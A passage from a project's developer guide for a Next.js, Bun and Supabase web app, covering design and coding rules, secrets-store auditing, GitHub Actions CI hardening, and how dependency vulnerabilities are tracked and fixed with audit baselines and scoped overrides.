- Radius: `--radius-sm` (2px) for plates and controls; circular avatars and
  status dots are the only everyday exceptions.
- Elevation: rules and borders carry hierarchy. Use `shadow-float` only for a
  floating overlay. Public cards use `shadow-none`.
- Motion: 300–500ms, `--ease-sensory`, and the existing reduced-motion guard.
  Do not add decorative animation or new WebGL to reading surfaces.

### Layout

Use the 12-column page grid and asymmetric spreads (8/4, 7/5, 5/7). One
primary action per band. Body copy stays between 60 and 70 characters. At
mobile widths, stacks are vertical and tap targets are at least 44px.

### Quality gates

- `bun run typecheck` — TS7 via `tsrs`.
- `bun run test` — Vitest.
- `bun run design:audit` — static check for banned public patterns.
- Playwright: a11y in light and dark on every public route, heading outline,
  no horizontal overflow at 320/390/768/1280, header fit, mobile navigation,
  contact form, and core journeys.
- Visual review at 390/768/1280 in both themes before calling a page finished.

## Coding Rules

1. **Tokens always** — no hardcoded hex, no arbitrary Tailwind values for brand colors.
2. **generateMetadata everywhere** — every `page.tsx` must export it; title and description must be unique.
3. **Sanitize all CMS content** — `sanitizeWPContent` before any `dangerouslySetInnerHTML`.
4. **No console.log in committed code** — enforced by oxlint.
5. **No layout shift** — always provide width/height on `next/image`; use `aspect-ratio` utilities for unknown-dimension embeds. For a CMS image, **measure the size rather than reserve a guess**: `measureImageSize` reads the intrinsic dimensions from the bytes, and a block that cannot be measured must render in a fixed frame — never neither. See [`docs/content-editor.md`](./docs/content-editor.md#an-image-is-measured-or-the-frame-is-fixed--never-neither).
6. **Server-only env reads** — `process.env.SUPABASE_SECRET_KEY` etc. are accessed as dotted properties, never spread into objects, never imported into client modules. Public `NEXT_PUBLIC_*` vars are safe to access anywhere.
7. **Exact dependency versions** — use `^` only; pin via `overrides` for any package with a known CVE. `bun audit` is what makes "known CVE" computable, and `bun run audit:deps` is the gate that enforces it. See [Dependency vulnerabilities](#dependency-vulnerabilities).
8. **MFA guards** — account-mutating operations must check MFA enrollment status server-side. See [`docs/mfa.md`](./docs/mfa.md).
9. **A `'use server'` module may only export async functions**, and the build
   enforces it — `Error: Only async functions are allowed to be exported in a "use
   server" file.` So a constant or a helper a *client* component needs cannot live
   beside the actions it describes, however much it belongs there. The CRM's
   numeric bounds live in [`src/lib/crm-limits.ts`](./src/lib/crm-limits.ts) and
   the step-up error discriminant in
   [`src/lib/mfa-guard.ts`](./src/lib/mfa-guard.ts). Each of those four was in the
   wrong file first, and the build said so.

---

## Vercel Free-Tier Conservation Mode

Vercel stopped serving this app at the 2026-12-02 cutover to the self-hosted
Podman host ([`docs/ops/self-hosted-backend.md`](docs/ops/self-hosted-backend.md));
the deploy lane itself was deleted on 2026-12-07.
This section records the free-tier constraints the caching and rate-limit
values were chosen under. Those values are still the defaults; the reasoning is
kept as the record of why, not as a plan to return.

The team shares one Fluid Active CPU pool (4 hrs / rolling 30 days). **Do not revert these settings without checking the Usage dashboard first.**

| Setting | Value | Reason |
|---|---|---|
| `cacheLife` for catalog/content | `"hours"` | Minimizes background revalidation renders |
| Middleware scope | `/account`, `/admin`, `/login` only | Middleware runs on every matched request |
| Image quality | `75` | Reduces transform CPU |
| Image cache | 31-day CDN TTL | Avoids repeat transforms |
| Logo | Served unoptimized | Tiny file; transform cost not worth it |
| Sitemap | `cacheLife: 'hours'`, one query per crawl wave | Not truly static — a real query is cheaper than re-rendering |
| Checkout rate limit | 10/min/IP | Stripe fraud + CPU protection |
| Contact rate limit | 3/10min/IP | Anon-key flood protection |
| Pre-push e2e | Playwright when push touches runtime surfaces | Delivery gate without punishing docs-only pushes |
| Function runtime | `bun --bun next start` in the Podman image | Route handlers and ISR renders run on Bun 1.4.5. **This does not cover the middleware**, which runs on the Edge runtime — see [Three runtimes, none of them Node](#three-runtimes-none-of-them-node). CI and the image pin the same exact release |
| Build command | `bun run --bun next build` | `--bun` is what stops Next's CLI being handed to a Node interpreter; the build and the server both run on Bun, and every route carries `revalidate: 900` |

**The hosted plan constrained configuration, not just performance.** (Historical:
this was Vercel's free tier, before the move to the self-hosted host.) A
`vercel.json` with a `* * * * *` cron failed the *build*, not just the schedule:
the free tier rejected sub-daily cron expressions, so the deployment for
`c6ebb3ff` never completed and `main` was left undeployable. It was reverted in
`47c12542`.

Nothing local catches this — the pre-push gate ran the full suite, the build and
112 e2e, all green, because the fault is a hosted-plan constraint rather than a
code defect. Before adding a platform config file, check the tier first.
Anything needing sub-daily scheduling must use Supabase `pg_cron`, not Vercel
crons.

---

## Secrets & configuration — three live stores, one reconciler

Credentials and runtime config live in three live places, each with a declared
contract and a pre-commit checker, plus the legacy Vercel store. Full inventory:
[`docs/secrets-and-config.md`](./docs/secrets-and-config.md).

| Store | Declared in | Checked by |
|---|---|---|
| Host environment (`.env.local`) | `scripts/vercel-env.mjs` (contract) | `scripts/check-vercel-env.mjs` |
| Supabase Edge Function secrets | `supabase/functions/secrets.manifest.mjs` | `scripts/check-edge-secrets.mjs` + `supabase.yml` |
| GitHub Actions secrets + variables | `scripts/ci-env.mjs` | `scripts/check-ci-env.mjs` |
| Supabase Vault | *unused, deliberately* | — |

- **`NEXT_PUBLIC_*` is public by construction** — Next inlines it into the client
  bundle. It belongs in the host environment (plain) and GitHub *Variables*,
  never in a Secrets store. Two real bugs came from getting this wrong.
- **Vault is the wrong tool here.** Every consumer needs the value at cold start
  without a database round trip. Vault only applies if a Postgres function or
  trigger needs a secret.

### The reconciler, and why it exists

All three checkers above are **offline** — they read source and YAML, so each proves
only that a manifest agrees with the code. None can see a dashboard. A live audit on
2026-09-27 found production drift in *every* category they claim to cover:
`STRIPE_SECRET_KEY`, `STRIPE_WEBHOOK_SECRET` and `APP_URL` unset, so commerce
returned 503; all three `NEXT_PUBLIC_*` values held as GitHub *secrets*, so fork PRs
build against empty config; a `required: true` variable never set; twelve
undeclared, unread secrets in the edge project including a `GITHUB_TOKEN`.

```bash
bun run secrets:audit       # reconcile all four live stores (read-only)
bun run secrets:baseline    # re-accept the current state
bun scripts/render-backend-env.mjs --site-url=https://test.indivisiblefairoaks.org  # host env
```

The audit is read-only by construction — no mutation path, because a linter that
can delete a live credential is a liability. It prints the fix command for each
finding. `sync-vercel-env.mjs` was that counterpart while Vercel served the app;
it is legacy now — the host environment is rendered by `render-backend-env.mjs`.

**Only `.env.local` and Vault are readable out.** The Supabase edge secret store
and the GitHub secret store are **write-only by platform design** — `supabase
secrets` has no `get` and returns digests, `gh secret list` returns names. A
value written to either cannot be copied to another store by anyone. Do not
design a rotation or migration that assumes otherwise.

Three properties are load-bearing. Do not "simplify" them away:

1. **An unreadable store is UNKNOWN, never empty.** Measured across all three
   CLIs: a non-zero exit means unauthorized, and exit 0 with zero names means
   genuinely empty. So the *operation's own exit code* is the signal, and
   ambiguously-parsed output is UNKNOWN rather than empty — the same class as the
   `grep '"name": "X"'` bug the `supabase.yml` comment documents.

   There is deliberately **no separate auth preflight**. The first version used
   `vercel whoami` and was wrong: a project-scoped token can read a project's env
   but fails `whoami`, so the preflight reported a readable store as UNKNOWN. A
   safety check that manufactures false negatives is worse than no check, because
   it looks like diligence. Use the least-privileged command the operation
   actually requires.
2. **A committed baseline** (`scripts/secrets-baseline.json`) accepts current drift,
   so a not-yet-clean repository does not sit permanently red — only a **new**
   finding fails. A ratchet, not a wall. Findings are fingerprinted
   `code:store:name`, insensitive to rewording.
3. **`scripts/secrets-registry.mjs`** supplies owner, blast radius and expected
   store — the axes a name list cannot express. It deliberately owns *no names*;
   those stay derived from the three manifests, so there is no fourth list to drift.

`.github/workflows/secret-audit.yml` runs the live reconciliation daily at 04:37 UTC
(not `:00`, when scheduled workflows contend for queue slots) and
on demand. It also asserts the hosted `_dmarc` policy via DNS-over-HTTPS
(`scripts/check-dmarc.mjs`, no credentials — DNS is public): enforcement stays
`quarantine`/`reject` and `rua` stays on the Cloudflare DMARC collector. Outstanding
fixes are listed in
[`docs/secrets-and-config.md`](./docs/secrets-and-config.md#outstanding-remediation-from-the-2026-09-27-live-audit).
Four functions deploy `--no-verify-jwt` and are therefore publicly callable, which
is why an unread credential sitting in the edge store is a finding, not a nit.

**`CRM_BROADCAST_FUNCTION_URL` was set in production on 2026-09-30** as a
non-sensitive Production config var. It takes effect on the next production
deployment; until then, every broadcast still fails safely with "the broadcast
sender is not configured on this deployment" and nothing is queued. Value:
`https://<project-ref>.supabase.co/functions/v1/crm-broadcast-send`. It is a
plain URL, not a credential, and the registry expects it in `vercel-var` — which is the
inverse of the mistake the audit exists to catch, since `vercel env add` stores values as
**Sensitive/Secret** by default. See
[`docs/crm-operations.md`](./docs/crm-operations.md#configuration).

**Setting the variable alone was not the fix and never could have been.**
`crm-broadcast-send` was not in `.github/workflows/supabase.yml`, so the variable
pointed production at a route no pipeline shipped — while `secrets.manifest.mjs` already
marked `RESEND_API_KEY` and `APP_URL` required *for that function*, so the workflow was
asserting secrets for code nothing deployed. It is now deployed by that workflow (JWT
verification on) and probed with the publishable key expecting a 401.

---

## CI configuration (GitHub Actions)

The required set lives in **`scripts/ci-env.mjs`**, and
`scripts/check-ci-env.mjs` diffs it against the workflow files. It runs in the
pre-commit gate, so drift fails at commit time rather than at 3am.

- **Historical: the retired self-hosted runner host carried no project Node.**
  `scripts/setup-runner.sh` used to install Node 20 "as a fallback for some
  tools"; nothing needed it, and a second runtime beside Bun is how a project
  ends up running under Node in production after a job quietly falls back to
  it. The only Node on that host was the GitHub Actions runner's *own*
  bundled runtime, which executes Node-based actions such as
  `actions/checkout`; it lives inside the runner package and is independent
  of the system Node. Delivery has since moved to GitHub-hosted images (see
  below). The invariant still holds: nothing in this repository's workflows
  uses `actions/setup-node`, and no project command can reach the runner's
  bundled copy.
- **The actions runner's bundled Node is on 24, because the actions are.**
  The workflow's actions were three majors behind — `actions/checkout@v4`,
  `actions/upload-artifact@v4` and `actions/cache@v4` — and every one of them
  targets **Node 20**, which the runners now deprecate:

  > Node.js 20 is deprecated. The following actions target Node.js 20 but are
  > being forced to run on Node.js 24: actions/checkout@v4,
  > actions/upload-artifact@v4.

  The upload action also emitted `punycode` and `url.parse()` deprecation
  warnings from its own code. `checkout` is on **v7**, `upload-artifact` on
  **v7** and `cache` on **v6** now, and every one of them runs on Node 24.
  `upload-artifact@v6` fixed the `punycode` deprecation outright.

  Three things had to be true for the jump to be safe, and all three were
  checked rather than assumed. The **runner** is `2.337.0`, and the Node 24
  majors require `2.327.1` or newer. The workflows set
  `persist-credentials: false` everywhere, which matters because
  `checkout@v6` changed *where* credentials are persisted when they are
  persisted at all. And `checkout@v7` blocks fork checkouts for
  `pull_request_target` and `workflow_run` by default. Ordinary workflows
  trigger on `pull_request` and `push`; the one exception is
  `schema-check-trusted.yml`, which opts in with
  `allow-unsafe-pr-checkout: true` because it checks out the merge ref's
  `supabase/migrations` as data and executes only base-branch scripts. Cone
  mode also materialises root-level files and files directly under `supabase`;
  they are PR-controlled data, and the copy step rejects a symlink in any of
  those components before reading it.
  See [`docs/ci-separation-plan.md`](./docs/ci-separation-plan.md) §2.

  The deprecation warnings are gone from the job logs, and the last Node 20
  in the toolchain went with them.
- **Trunk is gone, and it was the only thing on a developer machine that
  pulled a Node runtime.** `.trunk/trunk.yaml` enabled `node@26.8.1`,
  because two of trunk's linters — `markdownlint` and `svgo` — are npm
  packages, and trunk downloads that runtime into its own cache. Trunk was
  not wired into CI or into the lefthook gates (`trunk-check-pre-push` and
  `trunk-fmt-pre-commit` were disabled in favour of lefthook), so it
  downloaded a Node runtime in order to gate nothing. It is removed.
  `scripts/hooks/no-node-runtime.mjs` now has a rule for the shape it took —
  a `node@<version>` runtime declaration in a config file — so the same
  mistake cannot come back through a linter's settings. The distinction
  matters because "no Node anywhere" is the claim the project actually
  makes about *its* runtime, and a linter's interpreter is not the
  project's interpreter.
- **`NODE_OPTIONS` is not a memory control here.** It was, when the build ran
  on V8: `lint` capped at 2048 MB and `build-e2e` at 1280 MB, and both caps
  read like load-bearing safety rails. They were not. Every process in those
  jobs now runs on Bun, and Bun does not read `--max-old-space-size` from
  `NODE_OPTIONS` — measured on Bun 1.4.4, the heap limit is ~48 MB whether
  the variable is 768, 1280, 3584 or absent. The caps were removed with the
  V8 they were protecting. What actually bounds those jobs is
  `experimental.cpus: 1` (serial prerendering) and Playwright's
  `--workers=1`. See [`docs/ci-runners.md`](./docs/ci-runners.md).

- **`NEXT_PUBLIC_*` and `SUPABASE_PROJECT_REF` are repository *variables*, not
  secrets.** Next inlines `NEXT_PUBLIC_*` into the client bundle, so they are
  public by construction. Storing them as secrets also broke `ci.yml`: secrets
  are withheld from `pull_request` runs from forks, and `env.ts`'s `.default()`
  absorbed the empty value, so a fork PR built successfully against placeholder
  credentials.
- **The schema gate is split by what each half can answer.**
  `schema-check-trusted.yml` has two jobs. `Schema checks (PR, trusted)` runs
  on `pull_request_target` with **no credential**: it executes the base
  branch's scripts, checks out the merge ref's `supabase/migrations` as data
  (cone mode also materialises root-level files and files directly under
  `supabase`, which stay PR-controlled data), and checks immutability and SQL,
  so a PR cannot go red because the hosted project is behind. `Migration History` holds the read-only Supabase
  token and runs only when the `Supabase` workflow completes successfully on
  `main`, at the commit it migrated — never on `push`, so the two workflows
  cannot race. A missing token still fails the job rather than skipping it.
  The token-free checks that inspect PR source also stay in `ci.yml` under
  `Schema checks (PR)`. See [`docs/ci-separation-plan.md`](./docs/ci-separation-plan.md) §2.
- **A public repository blocks `pull_request_target` by default.** GitHub
  enforced its default Actions event policy on 2 December 2026. Without an
  applicable policy, a `pull_request_target` run ends as `startup_failure`
  before any job exists: zero jobs, no check-run annotation, no logs, and
  `gh run view` blames the workflow file. The message is only on the run page.
  The repository has one scoped policy, "Allow trusted schema workflow
  triggers", which allows `pull_request_target` **and** `workflow_run` for
  `schema-check-trusted.yml` only. It is an allowlist for that file, so a new
  trigger on the workflow needs the policy updated in the same change; the
  exact body and recreate command are in
  [`docs/ci-separation-plan.md`](./docs/ci-separation-plan.md) §2. Do not
  delete the trusted job to make the red X go away: `Schema checks (PR)` runs
  the PR's own workflow file, so it cannot replace a gate that runs base-branch
  code.
- **Delivery runs on GitHub-hosted runners; `Lint & Types` is ARM64.** The
  self-hosted ghrunner fleet has zero registered runners, so every job that
  targeted it queued indefinitely. The repository is public, so standard
  GitHub-hosted minutes are free. `Lint & Types` runs on `ubuntu-24.04-arm`
  (4 vCPU / 16 GiB) to keep the linux-arm64 path exercised: zizmor selects its
  `linux-arm64` asset, and `tsrs`, Biome and oxlint resolve native arm64
  binaries. Every other delivery job runs on `ubuntu-latest` (x64, 4 vCPU /
  16 GiB); there is no `ubuntu-latest-arm` label. `Runner Health` remains the
  only self-hosted workflow because it probes the fleet itself, and it queues
  while the fleet is empty, by design. The old fleet's capacity and failure
  history is in [`docs/ci-runners.md`](./docs/ci-runners.md); its diagnostic
  rule still applies — never diagnose a queue from the run list, ask the
  runners API. `ci.yml` keeps the branch-scoped group with
  `cancel-in-progress: true` for pull requests, and keys push runs by unique
  run id so a newer commit queues behind a run already testing an earlier one
  instead of cancelling it; `supabase.yml` is a separate workflow and never
  cancels.
- **Workflow security is a gate, not a review habit.** `bun run check:workflows`
  runs zizmor 1.33.1 over `.github/workflows` in `Lint & Types`, from a pinned
  release archive whose SHA-256 is recorded in the script. Template expansion in
  a `run:` block is the defect it exists to catch: pass values through `env:`
  and expand `$NAME`, never splice `${{ … }}` into shell source. Deliberate
  triggers and checkouts are suppressed inline with a reason, on the exact
  construct. Both workflow security gates use
  `scripts/pinned-release-binary.mjs` for the download, digest and extraction
  rule; the pins stay in each gate. See
  [`docs/workflow-security.md`](./docs/workflow-security.md).
- **A workflow must resolve, not just parse.** `bun scripts/check-actions-semantics.mjs`
  runs actionlint 1.7.12 over `.github/workflows` in `Lint & Types`, from a
  digest-pinned release with shellcheck disabled. It catches the errors the
  parser, the SHA-pin gate and zizmor all miss: `needs` naming no job, step
  output references to no step, unknown runner labels, invalid event filters
  and malformed expressions.
- **A workflow's shape is a gate too.** `bun scripts/check-workflow-hygiene.mjs`
  runs in `Lint & Types` and refuses a job with no `timeout-minutes` (GitHub's
  default is 360 minutes, so a wedged job holds a runner for six hours and the
  run reports `cancelled` instead of a failure; a job that calls a reusable
  workflow is exempt, because GitHub does not allow the key on that job shape),
  a workflow with no top-level
  `permissions:` (the grant would live in a settings page rather than the
  diff), and a `schedule` or `workflow_dispatch` workflow with no
  `concurrency:` group (neither trigger dedupes, so a second run starts beside
  the first — for `apply-migrations-manual.yml` that is two appliers). `360` is
  rejected because it *is* the default, and the rule is by trigger rather than
  blanket: an `issues:` handler must run once per event. It found all three on
  the tree it was written against. See
  [`docs/workflow-security.md`](./docs/workflow-security.md).
  Separately, `ci-gate-wiring.test.ts` pins every workflow that invokes
  `scripts/apply-migrations.mjs` to one shared `supabase-migrations` concurrency
  group with `cancel-in-progress: false`: concurrency groups are
  repository-wide, and two different names never serialize each other, so the
  manual fallback and `supabase.yml` could otherwise apply the same migrations
  at once — which is exactly when the fallback is used.

- **Historical fleet record (not the current delivery path).** Every job here
  sat `queued` for weeks because that container never registered.
  Its entrypoint mints a registration token from `api.github.com` before
  starting; with no DNS it failed, so GitHub never saw an X64 runner at all. The
  cause was the podman network: `ghrunner` had DNS enabled, so containers got
  aardvark-dns on `10.89.0.1`, which forwards to the host's systemd-resolved stub
  on `127.0.0.53` — a **loopback-only** address a bridge network cannot reach.
  Recreating the network with `--disable-dns` makes podman inject the real
  upstream itself, and the container registers within seconds.

  **The diagnostic trap is the part worth keeping.** The runners page listed a
  single runner — `personal-organicnz`, a hand-registered ARM64 Mac — and that
  was *accurate* rather than misleading: the real runner was missing because it
  had never registered. "The selector matches no runner" and "the runner does not
  exist" are indistinguishable from the repository, and an ARM64/X64 partial
  overlap looks exactly like a label bug. So never read this from the run list,
  where a queued job and an unservable selector are identical. Ask
  `gh api repos/:owner/:repo/actions/runners -q '.runners[].status'` **and**
  `-q '.runners[].labels[].name'` — and check that the runner you *expect* is on
  that list at all, not merely that its labels match.

  The host was the ceiling: the container ran with `Memory=1073741824`
  (1024 MiB) and `MemorySwap=4294967296` (4096 MiB, backed by 6 GB host swap),
  so jobs ended `cancelled` rather than `failed` once the cgroup was exhausted.
  On Bun, `NODE_OPTIONS` was not a memory control; the build stayed inside the
  cgroup with `experimental.cpus: 1` (serial prerendering) and Playwright's
  `--workers=1`. The full record is in [`docs/ci-runners.md`](./docs/ci-runners.md).
- **Do not put delivery jobs back on the self-hosted fleet without a measured
  reason.** The fleet is retained only for `Runner Health`; it has zero
  registered runners and cannot serve delivery. If it returns, pin a job there
  only with a measurement, and keep the e2e memory contract:
  1. **Memory**: `NODE_OPTIONS` is **not** a Bun memory control — Bun ignores
     `--max-old-space-size` (measured on 1.4.4). Keep prerendering serial with
     `experimental.cpus: 1` rather than adding a V8 heap cap that does nothing.
  2. **Next.js static page generation**: In `next.config.ts`, `isE2EBuild` must configure
     `experimental.cpus: 1` and `staticPageGenerationTimeout: 180` (or higher).
     The default 60s timeout triggers retry spirals (3 retries × dozens of pages)
     when static rendering touches swap, and multiple workers fight for RAM. 1 worker
     prerenders all 66 static pages cleanly in ~1.5 seconds.
  3. **Playwright worker limit**: Pass `--workers=1` in CI (or rely on `playwright.config.ts`'s
     `workers: 1` in CI) to prevent multiple concurrent Chromium instances from fighting
     against Next.js (`next start`) and the mock server for memory.
- **The local lefthook gates are therefore the real gates**, and they do run on
  every push: 42 pre-commit guards, then lint → unit → types → build →
  peer-deps → 185 Playwright specs, one worker. Migrations and Edge Functions are **not**
  deployed by hand: `supabase.yml` is the only delivery path and a push touching
  `supabase/**` is its trigger, so the fix and the deploy are one action. It pushed
  migrations to the hosted project at 20:56 on 2026-10-04 while its sibling
  `deploy` job failed on a type error — so after any partial failure, check whether
  schema moved before re-running. See
  [`docs/ci-runners.md`](./docs/ci-runners.md#migrations-and-edge-functions-ship-through-supabaseyml).
- **Every `supabase.yml` job has to pass for `Migration History` to report at
  all.** The hosted schema check is a `workflow_run` on a *successful* run, so a
  red job leaves it unrun rather than failed. Two steps therefore separate
  delivery from operation. A stale `src/types/supabase.ts` is a hard failure
  whose freshly generated bytes are uploaded as the `supabase-types-generated`
  artifact — `gh run download`, commit, no Management API token — because a
  runner cannot push the fix and `--local` would need a stack no job runs.
  `Install ICE scan schedule` runs `check-ice-scan-health.mjs --install-only`:
  the Vault secrets and pg_cron rows it writes are the gate, while pipeline
  freshness is reported with the owner action (a stopped container or a down
  tunnel rejects every scheduled call and records no crawl tick) and stays a hard
  failure in `ice-scan-watchdog.yml` every 20 minutes. A required check that
  can never pass is not a gate, and `src/lib/__tests__/ci-gate-wiring.test.ts`
  pins the split.
- **Every workflow declares an explicit `permissions:` block.** Two that hold
  credentials previously inherited the repository default, which may grant
  write. `scripts/check-workflow-hygiene.mjs` enforces it, so a new workflow
  cannot arrive without one.
- `SUPABASE_SECRET_KEY` bypasses RLS entirely. It is scoped to one scheduled
  workflow; a leak makes the row-level security model decorative.
- Full inventory and rationale: [`docs/ci-secrets.md`](./docs/ci-secrets.md).
- All four stores together: [`docs/secrets-and-config.md`](./docs/secrets-and-config.md).
- **Repository security settings** — secret scanning, push protection and
  Dependabot security updates — are not a store, but they are asserted nightly
  by `scripts/check-github-security.mjs` for the same reason: a control that
  exists only in a dashboard is a control nobody can review.

## Dependency vulnerabilities

`bun audit` is the Bun-native equivalent of `npm audit`, and it is the only
thing in this repository that makes "a package with a known CVE" — coding
rule 7 — computable rather than aspirational. `bun run audit:deps`
(`scripts/check-vulnerabilities.mjs`) runs it in CI.

**It is a ratchet, not a wall.** The tree cannot be advisory-free today, and
a permanently-red gate is not a gate. So the accepted set lives in
`scripts/vulnerabilities-baseline.json`, one entry per advisory, **each with
the reason it was accepted** — and the gate fails in both directions: a new
advisory fails, *and* a baselined advisory that has stopped applying fails,
so a fix has to delete its own excuse rather than leave a stale one behind.
This is the same shape as `scripts/data-points-baseline.json` and
`scripts/secrets-baseline.json`, for the same reason.

**An advisory database that cannot be read is UNKNOWN, never clean.** The
local default is to report UNKNOWN and continue, because a network outage is
not a defect in this repository; `--strict` turns it into a failure. Both CI
invocations pass `--strict`, because a green job that measured nothing is not
evidence. The output says UNKNOWN either way, so it is never mistaken for a
pass.

**It runs on a clock as well as on a commit.** CI runs the gate when a commit
does, which answers "is this tree vulnerable today" — but an advisory
published tomorrow against a package already in `bun.lock` changes that answer
without changing a file, and then nothing runs. `.github/workflows/dependency-audit.yml`
re-runs the same script against the same baseline daily at 05:23 UTC. Both
CI invocations pass `--strict`, for the reason above: a job whose entire
purpose is to consult the advisory database has produced no evidence if it
cannot reach it, and a green that measured nothing is worse than a red. The job
installs nothing — `bun audit` reads `package.json` and
`bun.lock`, and the gate script imports only committed files — so auditing a
compromised package cannot execute it.

**The `tar` advisories were fixed by moving the whole tree to `tar` 8.1.2.**
The 19 newly reported IDs, plus the previously accepted
`GHSA-25mm-r35j-6hgm`, are all cleared by `tar` 8.1.2; most are fixed only in
the 8 line, one (`GHSA-ph3c-p786-j4rp`) is also fixed in 7.5.24, and no 7.x
release clears the set. The override is repository-wide, and three Vercel CLI
consumers need small compatibility patches because they use version-7 shapes:
`extract({ sync: true })` in `@vercel/container`, a piped `extract()` whose `C`
shorthand selects the directory and whose return value is a stream in
`@vercel/fun`, and a piped `extract()` plus callback-based `create()` in
`@mapbox/node-pre-gyp`. The patches in `patches/` use `extractSync`, `input`,
and the promise forms, respectively. Bun keys a patch by the exact package
version, so a future Vercel bump can leave the key stale and silently skip the
patch. The installed-patch guard in
`src/lib/__tests__/dependency-patches.test.ts` asserts each exact version,
patch file and applied marker; a silent drop fails the unit suite instead of
shipping, which is the signal to refresh or remove the compatibility patch.
`tar` 8
raises `engines.node` to 22, but this repository runs Bun and the CLI is
invoked through `bun --bun`, so no Node toolchain is introduced. The baseline
entry for the old advisory is deleted — not replaced — so a tar regression
will fail the ratchet.

**The baseline was reduced from 75 advisories to 19, then grew to 38 when the
`tar` batch arrived**, and the shape of the original work is worth recording
because it is not the shape you expect:

- **`next` 16.3.2 → 16.3.8** carried three *critical* advisories. `bun audit
  fix` bumped the pin; the repo pins `next` exactly, so that is a deliberate
  pin bump and the build and the full suite were re-run against it. The pin has
  since moved on through the same exact-pin process; this records the advisory
  fix, not the current version.
- **Most of the rest were inside the `vercel` CLI's dependency tree** — a
  devDependency, not shipped code, whose vulnerable paths (TOML/YAML
  parsing, schema validation, path matching) this repository does not
  exercise. The fixes needed *major* bumps against packages pinned to an
  exact version, which is where a naive fix breaks the tool.
- **Bun's `overrides` support nested scope**, which is what made the
  dangerous ones safe: `"@vercel/node": { "undici": "6.28.1" }` moves that
  one subtree without dragging every other copy of `undici` with it. A flat
  `overrides` entry for `minimatch` would have forced the 3.x copy to 10.x.
- **The Vercel CLI was verified end to end afterwards** — `vercel whoami`
  against the live API, under Bun — because "the CLI still starts" is not
  evidence that its HTTP stack still works.

**One more arrived later, and it was the only one in a *shipped* dependency.**
`vgpu` — a runtime dependency, for the WebGPU components — pins
`@modelcontextprotocol/server` at exactly `2.0.0`, and three advisories
landed against it: two `high` (a shared transport delivering one HTTP
client's messages to another; a single request exhausting server memory
during validation) and one `moderate` (bearer authentication accepting tokens
issued for another service). All three are fixed in `2.3.0`.

The fix is the nested-scope override the same section documents:

```json
"overrides": {
  "vgpu": { "@modelcontextprotocol/server": "2.3.1" }
}
```

`2.3.1` rather than `2.3.0` because it is the latest patch of the fixed
line, and it is a **minor** bump within the same major, so the MCP SDK's
surface is unchanged. The scope matters: `vgpu` is the only package that
depends on the MCP server, and a *flat* override would have applied to every
copy of it in the tree.

The MCP SDK is vgpu's dev-facing tooling; the browser bundle uses
`@vgpu/core` and `@vgpu/wgsl`, so the vulnerable code is not shipped to a
visitor. That is a reason to fix it rather than accept it — the SDK runs on
the server, where a shared transport is exactly the kind of thing that gets
exercised — and it is not a reason to leave it. The build and the full e2e
suite (which exercise the five vgpu components) were re-run against the
override.

**Nineteen advisories remain, and every one of them is in a devDependency's
tree.** Sixteen `undici`, two `@fastify/busboy` and one `zod`, all reachable
only through the `vercel` CLI — the `zod` one through `@vercel/backends` and
`@vercel/cli-auth`, while the project's own runtime `zod` is `^4.6.7` and
clean. The baseline carries that reason against each entry, and the shipped
tree gate below is what keeps the claim honest. The set is not frozen:
`braces` was accepted here while it had no fix and is no longer reported at
all, so its entry went with the advisory.

**The shipped tree is a second, independent gate — and it has no baseline.**
The baseline is a *whole-tree* ratchet, and the reason recorded against the
accepted advisory is a **manual claim about reachability**: "reachable only
through `ts-morph` inside the `vercel` CLI's tree, which is a devDependency
and is not shipped". A manual claim is exactly the kind of thing that stops
being true without anyone noticing — and the baseline is keyed on the GHSA
id, so it knows nothing about which packages ship. Promote `vercel` to a
runtime dependency and the baseline would still accept it.

So `scripts/check-vulnerabilities.mjs` makes **two** statements, from two
different computations:

| Gate | Computation | Tolerance |
|---|---|---|
| The whole tree | `bun audit --json` | A ratchet against the baseline: new fails, stale fails. |
| The **shipped** tree | `bun audit --production --json` | **Zero.** No baseline, no exceptions. |

`bun audit --production` computes the second set itself, from the dependency
graph, rather than from a claim in a JSON file. It reports "No
vulnerabilities found (checked 261 packages)" — so every accepted advisory
really is dev-only, and that is now a *measured* fact.

**The two halves are independent, and injection shows it:** promoting a
package whose advisory the baseline *accepts* to `dependencies` leaves the
whole-tree half passing — the id is listed — while the production half fails,
because it computes reachability from the dependency graph instead of reading
the baseline. That is the scenario the baseline alone cannot catch. It was
demonstrated this way when `braces` was the accepted advisory; the mechanism
does not depend on which advisory it is.

### Supabase Edge Function secrets — a *separate* store

`supabase functions deploy` ships **code only**. `supabase.yml` never runs
`supabase secrets set`, so these values are set by hand in the dashboard and CI
could not see them. The `verify` job's probes all fail on a validation or method
check that runs *before* any secret is read, so a missing `STRIPE_SECRET_KEY`
deployed green and broke silently.

- `supabase/functions/secrets.manifest.mjs` declares what each function needs;
  `scripts/check-edge-secrets.mjs` (pre-commit) keeps it in sync with the code and
  with `env.example.md`, and `supabase.yml` asserts the required ones are actually
  set in the hosted project.
- Platform-injected (`SUPABASE_URL`, `SUPABASE_ANON_KEY`,
  `SUPABASE_SERVICE_ROLE_KEY`) are absent from `secrets list` by design — do not
  add them to the required list.
- **`APP_URL` currently defaults to the apex, which 302s to Google Sites.** WALL-E
  citations and Stripe return URLs therefore point somewhere that does not serve
  the app. It must be set to the staging host now and the apex at cutover.
- **Supabase Vault is not used.** Environment injection is correct at this size —
  every consumer is an edge function here and needs the value at cold start. Vault
  earns its place only when a Postgres function or trigger needs a secret.
- The edge `checkout` function carried the **entire NZD bug** independently of the
  Next app and was directly reachable. `src/lib/__tests__/commerce-parity.test.ts`
  now asserts `_shared/commerce.ts` and `src/config/commerce.ts` agree.

---

## Delivery Gates (lefthook)

- **pre-commit**: secrets, migration guards, RLS/SECURITY DEFINER, Biome, oxlint, typecheck, env contracts (local `.env`, the GitHub Actions inventory, and the secrets registry in `--offline` mode — no network, because a hook that needs a token is a hook that gets bypassed), lockfile pairing, data-points seed↔reader↔fallback consistency (`scripts/check-data-points.mjs` — a seed nobody reads, a read nobody seeds, and a wired fallback that disagrees with its seed all fail, with accepted findings annotated in `scripts/data-points-baseline.json`, and that ratchet only shrinks), documentation numeric claims (`scripts/check-doc-claims.mjs` re-derives guard counts, the suppression baseline, `lefthook.yml`'s length, spec totals and the two coverage floors from their sources of truth), documentation drift (`scripts/check-doc-drift.mjs` fails when a document names a deleted editor surface; the stale-name list lives in the script, so a document must not repeat it), the no-Node-runtime guard (`scripts/hooks/no-node-runtime.mjs` — a Node shebang, a second package manager or a `setup-node` step works on a laptop with Node installed and breaks on every runner this project has; and a local binary invoked as `bun <bin>` rather than `bun --bun <bin>`, which hands the program to Node.js wherever Node.js is installed and to Bun only where it is not — the same divergence, wearing a different hat. 